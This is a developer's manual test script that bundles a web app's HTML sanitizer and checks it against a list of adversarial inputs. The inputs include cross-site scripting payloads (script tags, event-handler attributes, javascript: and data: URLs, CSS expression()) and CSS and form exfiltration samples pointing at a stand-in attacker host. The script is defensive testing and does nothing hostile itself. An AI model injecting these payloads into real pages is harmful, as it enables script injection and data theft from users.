#!/usr/bin/env node
// Adversarial verification for sanitizeGeneratedHtml() in
// src/services/htmlService.ts. Not wired into a test runner (none exists
// in this workspace) — run manually with:
//   node scripts/verify-html-sanitizer.mjs
// It esbuild-bundles the real service module to a temp file (so relative
// imports resolve the same way production does) and exercises the
// exported sanitizer against adversarial HTML payloads.
import { execFileSync } from "node:child_process";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const workDir = mkdtempSync(join(tmpdir(), "verify-html-sanitizer-"));
const entryPath = join(workDir, "entry.ts");
// CJS output: sanitize-html pulls in postcss, which uses dynamic
// `require()` internally that esbuild's ESM output can't support. CJS
// handles it natively, and Node can still `import()` a `.cjs` file.
const bundlePath = join(workDir, "bundle.cjs");
const htmlServicePath = join(
  import.meta.dirname,
  "..",
  "src",
  "services",
  "htmlService",
);

writeFileSync(
  entryPath,
  `export { sanitizeGeneratedHtml } from ${JSON.stringify(htmlServicePath)};\n`,
);

// Fully self-contained bundle (no --external) so the temp file can run from
// outside the project tree without relying on node_modules resolution.
execFileSync(
  "npx",
  [
    "esbuild",
    entryPath,
    "--bundle",
    "--platform=node",
    "--format=cjs",
    `--outfile=${bundlePath}`,
  ],
  { cwd: import.meta.dirname, stdio: "inherit" },
);

// The bundled module also initializes the app's pino logger as a side
// effect of import. Its dev-mode pretty-print transport spawns a worker
// thread that can't resolve correctly from a temp file outside the
// project tree — force the production (non-worker-thread) logger path,
// which is irrelevant to what this script actually verifies.
process.env.NODE_ENV = "production";

const { sanitizeGeneratedHtml } = await import(bundlePath);
rmSync(workDir, { recursive: true, force: true });

const cases = [
  {
    name: "script tag",
    input: '<div>hi</div><script>alert(1)</script>',
    mustNotContain: ["<script"],
  },
  {
    name: "onerror image (img not even allowed)",
    input: '<img src=x onerror="alert(1)">',
    mustNotContain: ["onerror", "<img"],
  },
  {
    name: "svg onload",
    input: '<svg onload="alert(1)"><circle /></svg>',
    mustNotContain: ["<svg", "onload"],
  },
  {
    name: "onclick on allowed tag",
    input: '<div onclick="alert(1)">click me</div>',
    mustNotContain: ["onclick"],
  },
  {
    name: "javascript: URL via href (a not allowed)",
    input: '<a href="javascript:alert(1)">click</a>',
    mustNotContain: ["<a", "javascript:"],
  },
  {
    name: "data: URL iframe",
    input: '<iframe src="data:text/html,<script>alert(1)</script>"></iframe>',
    mustNotContain: ["<iframe", "data:"],
  },
  {
    name: "CSS expression()",
    input: '<div style="width: expression(alert(1));">x</div>',
    mustNotContain: ["expression("],
  },
  {
    name: "CSS url() exfiltration",
    input: '<div style="background: url(https://evil.example/leak);">x</div>',
    mustNotContain: ["url("],
  },
  {
    name: "form + input",
    input: '<form action="https://evil.example"><input name="x"></form>',
    mustNotContain: ["<form", "<input"],
  },
  {
    name: "style tag with injected CSS",
    input: '<style>body{display:none}</style><div>x</div>',
    mustNotContain: ["<style"],
  },
  {
    name: "legit content survives",
    input:
      '<div style="color: hsl(var(--primary)); padding: 12px;"><h2>Тариф «Старт»</h2><p>Описание</p></div>',
    mustContain: ["Тариф", "hsl(var(--primary))", "<h2>"],
  },
];

let failures = 0;
for (const c of cases) {
  const out = sanitizeGeneratedHtml(c.input);
  const lowerOut = out.toLowerCase();
  for (const forbidden of c.mustNotContain ?? []) {
    if (lowerOut.includes(forbidden.toLowerCase())) {
      failures++;
      console.error(`FAIL [${c.name}]: output still contains "${forbidden}"`);
      console.error(`  input:  ${c.input}`);
      console.error(`  output: ${out}`);
    }
  }
  for (const required of c.mustContain ?? []) {
    if (!out.includes(required)) {
      failures++;
      console.error(`FAIL [${c.name}]: output missing "${required}"`);
      console.error(`  input:  ${c.input}`);
      console.error(`  output: ${out}`);
    }
  }
}

if (failures > 0) {
  console.error(`\n${failures} adversarial check(s) failed.`);
  process.exit(1);
} else {
  console.log(`All ${cases.length} adversarial sanitizer checks passed.`);
}
